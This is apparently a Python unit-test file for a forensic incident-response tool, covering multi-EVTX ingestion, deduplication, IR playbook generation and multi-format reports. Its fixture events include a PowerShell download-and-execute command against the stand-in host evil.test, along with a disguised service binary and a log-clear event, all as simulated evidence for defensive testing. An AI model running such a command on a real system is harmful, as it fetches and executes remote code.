"""Unit tests for Multi-EVTX ingestion, IR Playbooks, and Multi-Format Reports."""

import json
from pathlib import Path

from parsers.evtx_parser import parse_multiple_evtx, discover_evtx_files, normalize_event_dict
from parsers.memory_parser import parse_volatility_data
from models.inference_orchestrator import ForensicInferenceOrchestrator
from core.playbooks import PlaybookGenerator
from core.report_generator import ForensicReportGenerator


def test_multi_evtx_merge_and_dedup(tmp_path):
    # Create two EVTX JSON files: one Security/Sysmon, one PowerShell/LogClear/ServiceInstall
    f1 = tmp_path / "evtx_part1.json"
    f2 = tmp_path / "evtx_part2.json"

    f1.write_text(json.dumps([
        {
            "EventID": 4688,
            "EventRecordID": 101,
            "timestamp": "2026-12-20T10:00:00Z",
            "pid": 1200,
            "ppid": 500,
            "image": r"C:\Windows\System32\cmd.exe",
            "command_line": "cmd.exe /c whoami",
            "user": "CORP\\alice",
        },
        {
            "EventID": 1102,
            "EventRecordID": 102,
            "timestamp": "2026-12-20T10:01:00Z",
            "EventData": {"SubjectUserName": "CORP\\alice", "Channel": "Security"},
            "System": {"EventID": 1102, "EventRecordID": 102, "Channel": "Security"},
        },
    ]), encoding="utf-8")

    f2.write_text(json.dumps([
        # Duplicate of record 101 (should be deduplicated)
        {
            "EventID": 4688,
            "EventRecordID": 101,
            "timestamp": "2026-12-20T10:00:00Z",
            "pid": 1200,
            "ppid": 500,
            "image": r"C:\Windows\System32\cmd.exe",
            "command_line": "cmd.exe /c whoami",
            "user": "CORP\\alice",
        },
        # PowerShell ScriptBlock 4104
        {
            "System": {"EventID": 4104, "EventRecordID": 55, "Channel": "Microsoft-Windows-PowerShell/Operational"},
            "EventData": {"ScriptBlockText": "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.test/s.ps1')"},
            "timestamp": "2026-12-20T10:02:00Z",
        },
        # Service Install 7045
        {
            "System": {"EventID": 7045, "EventRecordID": 77, "Channel": "System"},
            "EventData": {"ServiceName": "UpdaterSvc", "ImagePath": r"C:\Windows\Temp\svch0st.exe"},
            "timestamp": "2026-12-20T10:03:00Z",
        },
    ]), encoding="utf-8")

    events, summary = parse_multiple_evtx([f1, f2])
    assert len(summary) == 2
    assert len(events) == 4  # 5 total minus 1 duplicate
    eids = {e.event_id for e in events}
    assert {4688, 1102, 4104, 7045}.issubset(eids)


def test_playbooks_and_multiformat_reports():
    events, summary = parse_multiple_evtx(["sample_data/evtx_sample.json"])
    mem = parse_volatility_data(
        "sample_data/volatility_pslist.json",
        "sample_data/volatility_malfind.json",
        "sample_data/volatility_netscan.json",
    )
    orch = ForensicInferenceOrchestrator(
        tabular_weights_path="models/downloaded models/forensic_bundle_v2.joblib",
        graph_weights_path="models/downloaded models/forensic_gcn_2layer.pt",
        rag_db_path="models/downloaded models/chroma_rag_db/chroma.sqlite3",
    )
    results = orch.analyze(events, mem, case_id="CASE-PB-TEST")

    pb_gen = PlaybookGenerator()
    playbooks = pb_gen.generate_playbooks(results, memory_artifacts=mem)
    assert len(playbooks) >= 2
    pb_ids = {p["playbook_id"] for p in playbooks}
    assert "PB-IR-T1055" in pb_ids  # RWX injection playbook triggered
    pb_md = pb_gen.export_playbooks_markdown("CASE-PB-TEST", playbooks)
    assert "PICERL" in pb_md and "Stop-Process" in pb_md

    rep_gen = ForensicReportGenerator()
    md_rep = rep_gen.build_markdown_report(results, playbooks=playbooks, evtx_summary=summary)
    html_rep = rep_gen.build_html_report(results, playbooks=playbooks, evtx_summary=summary)
    json_rep = rep_gen.build_json_package(results, playbooks=playbooks, evtx_summary=summary)

    assert "CASE-PB-TEST" in md_rep
    assert "<!DOCTYPE html>" in html_rep and "PB-IR-T1055" in html_rep
    parsed_json = json.loads(json_rep)
    assert parsed_json["metrics"]["total_events"] == len(events)
    assert len(parsed_json["playbooks"]) == len(playbooks)
